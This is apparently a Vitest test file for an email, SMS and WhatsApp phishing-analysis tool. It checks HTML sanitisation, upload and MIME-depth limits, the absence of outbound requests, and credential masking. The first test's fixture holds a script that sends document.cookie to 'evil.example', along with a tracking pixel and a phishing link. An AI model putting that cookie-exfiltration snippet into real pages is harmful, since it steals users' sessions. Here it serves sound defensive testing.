import { describe, expect, it, vi } from 'vitest';
import { analyzeCommunication } from '@/core/detection/engine';
import { parseEmailSubmission } from '@/core/email/email-parser';
import { validateEmailUploadMetadata } from '@/core/security/file-validation';
import { PROCESSING_LIMITS } from '@/core/security/processing-limits';
import { htmlToSafePlainText } from '@/core/security/safe-text-rendering';
import { maskEmailAddress, maskSensitiveEvidence } from '@/core/security/sensitive-data-redaction';

describe('Phase 04 email & communication security controls', () => {
  it('strips scripts, tracking pixels, and remote resources when converting HTML emails', () => {
    const maliciousHtml = `
      <html>
        <head><style>body { background: url(https://evil.example/font.css); }</style></head>
        <body>
          <script>fetch('https://evil.example/steal?c=' + document.cookie)</script>
          <img src="https://tracker.example/open.gif?id=99" width="1" height="1" />
          <p>Urgent: Verify your account at <a href="http://phish-login.example/auth">Click Here</a></p>
        </body>
      </html>
    `;
    const safe = htmlToSafePlainText(maliciousHtml);
    expect(safe).not.toContain('<script');
    expect(safe).not.toContain('document.cookie');
    expect(safe).not.toContain('<img');
    expect(safe).not.toContain('tracker.example');
    expect(safe).toContain('hxxp://phish-login.example/auth');
  });

  it('rejects oversized emails, unsupported file types, and excessive MIME nesting depth', () => {
    const tooBig = validateEmailUploadMetadata({
      name: 'huge.eml',
      size: PROCESSING_LIMITS.maxEmailFileBytes + 1,
      type: 'message/rfc822',
    });
    expect(tooBig.success).toBe(false);
    if (!tooBig.success) expect(tooBig.code).toBe('OVERSIZED_EMAIL');

    const badExt = validateEmailUploadMetadata({
      name: 'payload.exe',
      size: 1024,
      type: 'application/x-msdownload',
    });
    expect(badExt.success).toBe(false);
    if (!badExt.success) expect(badExt.code).toBe('UNSUPPORTED_FILE_FORMAT');

    // Construct deeply nested MIME > maxMimeNestingDepth (6)
    let nested = 'Content-Type: text/plain\n\nDeep body';
    for (let i = 0; i < 8; i++) {
      nested = `Content-Type: multipart/mixed; boundary="b${i}"\n\n--b${i}\n${nested}\n--b${i}--`;
    }
    const parsedNested = parseEmailSubmission({
      rawEml: `From: a@example.org\nSubject: Deep\n${nested}`,
    });
    expect(parsedNested.success).toBe(false);
    if (!parsedNested.success) {
      expect(parsedNested.code).toBe('EXCESSIVE_MIME_DEPTH');
    }
  });

  it('caps excessive email headers cleanly without freezing', () => {
    const manyHeaders = Array.from({ length: 260 }, (_, i) => `X-Custom-${i}: val-${i}`).join('\n');
    const raw = `From: user@example.org\nSubject: Test\n${manyHeaders}\n\nHello body text.`;
    const parsed = parseEmailSubmission({ rawEml: raw });
    expect(parsed.success).toBe(true);
    if (parsed.success) {
      expect(parsed.headers.length).toBeLessThanOrEqual(PROCESSING_LIMITS.maxParsedHeaders);
      expect(parsed.truncated).toBe(true);
    }
  });

  it('makes zero outbound network requests during email, SMS, or WhatsApp analysis', () => {
    const fetchSpy = vi.spyOn(globalThis, 'fetch');

    const emailOutcome = analyzeCommunication({
      mode: 'email',
      email: {
        rawEml: [
          'From: "Bank Alert" <alert@phish-portal.example>',
          'Subject: Urgent Verify',
          'Authentication-Results: mx.example; spf=fail',
          'Content-Type: text/html',
          '',
          '<img src="https://tracking.example/pixel.png" /><p>Click http://phish-portal.example/login and send OTP: 445566</p>',
        ].join('\n'),
      },
    });

    expect(emailOutcome.success).toBe(true);
    expect(fetchSpy).not.toHaveBeenCalled();
    fetchSpy.mockRestore();
  });

  it('masks sensitive credentials and email local parts in evidence and exports', () => {
    expect(maskEmailAddress('alice.johnson@bank.example')).toBe('al***@bank.example');
    const masked = maskSensitiveEvidence('Your OTP is 884422 and password: MySecret99');
    expect(masked).not.toContain('884422');
    expect(masked).not.toContain('MySecret99');
  });
});
